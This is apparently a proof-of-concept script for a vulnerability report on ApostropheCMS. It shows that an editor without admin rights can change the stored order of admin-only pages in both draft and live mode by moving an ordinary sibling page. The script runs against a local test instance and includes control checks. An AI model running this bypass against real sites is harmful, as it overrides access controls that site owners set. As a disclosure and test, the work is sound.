#!/usr/bin/env python3
"""Same-parent page move lets a non-admin editor re-rank admin-only (board-page)
children of an admin-only parent, in draft AND published (live) mode.
Usage: python3 -I proof.py http://127.0.0.1:3000
"""
import json, sys, time, random, string, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:3000').rstrip('/')
API = BASE + '/api/v1'
PW = 'Local-test-only-0001!'


def call(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(API + path, data=data, method=method)
    req.add_header('Content-Type', 'application/json')
    if token:
        req.add_header('Authorization', 'Bearer ' + token)
    try:
        with urllib.request.urlopen(req, timeout=60) as r:
            raw = r.read()
            return r.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors='replace')


def login(username, password):
    for _ in range(5):
        st, d = call('POST', '/@apostrophecms/login/login',
                     body={'username': username, 'password': password, 'session': False})
        if st == 200 and isinstance(d, dict) and d.get('token'):
            return d['token']
        time.sleep(2)
    return None


def fail(msg):
    print('FAIL: ' + msg)
    print('PROOF: FAILED')
    sys.exit(1)


def create_page(token, title, ptype, target, position='lastChild'):
    st, d = call('POST', '/@apostrophecms/page?aposMode=draft', token,
                 {'title': title, 'type': ptype, '_targetId': target, '_position': position})
    if st != 200:
        fail('admin could not create page %s: %s %s' % (title, st, d))
    st2, d2 = call('POST', '/@apostrophecms/page/%s/publish' % d['_id'], token, {})
    if st2 != 200:
        fail('admin could not publish page %s: %s %s' % (title, st2, d2))
    return d['aposDocId']


def ranks(admin, ids, mode):
    out = {}
    for name, doc_id in ids.items():
        st, d = call('GET', '/@apostrophecms/page/%s:en:%s?aposMode=%s' % (doc_id, mode, mode), admin)
        if st != 200:
            fail('admin could not read %s (%s): %s' % (name, mode, st))
        out[name] = d['rank']
    return out


def main():
    sfx = ''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(6))
    admin = login('siteadmin', PW)
    if not admin:
        fail('siteadmin login failed (admin is used only to set up test data)')

    # --- setup (admin): a fresh low-privileged editor account ---
    ed_user, ed_pw = 'proof-editor-' + sfx, 'Proof-pass-0001!' + sfx
    st, d = call('POST', '/@apostrophecms/user', admin,
                 {'title': 'Proof editor ' + sfx, 'username': ed_user, 'password': ed_pw,
                  'email': ed_user + '@example.invalid', 'role': 'editor'})
    editor = login(ed_user, ed_pw) if st == 200 else None
    if not editor:
        print('note: could not create a fresh editor (%s), using the existing "editor" account' % st)
        editor = login('editor', PW)
    if not editor:
        fail('editor login failed')

    # --- setup (admin): admin-only section with two admin-only children and one ordinary child ---
    st, home = call('GET', '/@apostrophecms/page?aposMode=draft', admin)
    if st != 200:
        fail('cannot read home page')
    home_id = home['_id']
    sec = create_page(admin, 'Proof section ' + sfx, 'board-page', home_id)
    r1 = create_page(admin, 'Proof restricted A ' + sfx, 'board-page', sec + ':en:draft')
    r2 = create_page(admin, 'Proof restricted B ' + sfx, 'board-page', sec + ':en:draft')
    nt = create_page(admin, 'Proof ordinary child ' + sfx, 'default-page', sec + ':en:draft')
    ids = {'restrictedA': r1, 'restrictedB': r2, 'ordinary': nt}

    before_pub = ranks(admin, ids, 'published')
    before_dr = ranks(admin, ids, 'draft')
    print('before  published ranks:', before_pub)
    print('before  draft     ranks:', before_dr)

    # --- controls: the permission rules hold for the editor ---
    st, d = call('PATCH', '/@apostrophecms/page/%s:en:draft' % r1, editor, {'title': 'hacked'})
    print('control 1: editor PATCH of an admin-only board-page ->', st)
    if st == 200:
        fail('control 1 unexpectedly succeeded; rules not in force')
    st, d = call('POST', '/@apostrophecms/page?aposMode=draft', editor,
                 {'title': 'Editor own page ' + sfx, 'type': 'default-page',
                  '_targetId': home_id, '_position': 'lastChild'})
    if st != 200:
        fail('editor could not create own page: %s %s' % (st, d))
    own = d['_id']
    st, d = call('PATCH', '/@apostrophecms/page/' + own, editor,
                 {'_targetId': sec + ':en:draft', '_position': 'firstChild'})
    print('control 2: editor moving own page INTO the admin-only section (GHSA-wr5r-wqp2-x4fh fix) ->', st)
    if st == 200:
        fail('control 2 unexpectedly succeeded')
    if ranks(admin, ids, 'published') != before_pub or ranks(admin, ids, 'draft') != before_dr:
        fail('ranks changed during controls')
    print('controls OK: editor cannot edit board-pages nor move pages into the admin-only section')

    # --- the gap: same-parent move of the ordinary child re-ranks the admin-only siblings ---
    st, d = call('PATCH', '/@apostrophecms/page/%s:en:draft' % nt, editor,
                 {'_targetId': sec + ':en:draft', '_position': 'firstChild'})
    print('gap: editor same-parent move of ordinary child to firstChild ->', st)
    if st != 200:
        fail('same-parent move rejected: %s %s' % (st, d))
    after_pub = ranks(admin, ids, 'published')
    after_dr = ranks(admin, ids, 'draft')
    print('after   published ranks:', after_pub)
    print('after   draft     ranks:', after_dr)

    changed = [k for k in ('restrictedA', 'restrictedB')
               if after_pub[k] != before_pub[k] and after_dr[k] != before_dr[k]]
    order_flipped = after_pub['ordinary'] < after_pub['restrictedA'] and before_pub['ordinary'] > before_pub['restrictedA']
    if len(changed) == 2 and order_flipped:
        print('editor changed the stored rank of admin-only board-pages %s in draft AND published mode' % changed)
        print('PROOF: OK')
        sys.exit(0)
    fail('restricted ranks not changed as expected')


if __name__ == '__main__':
    main()
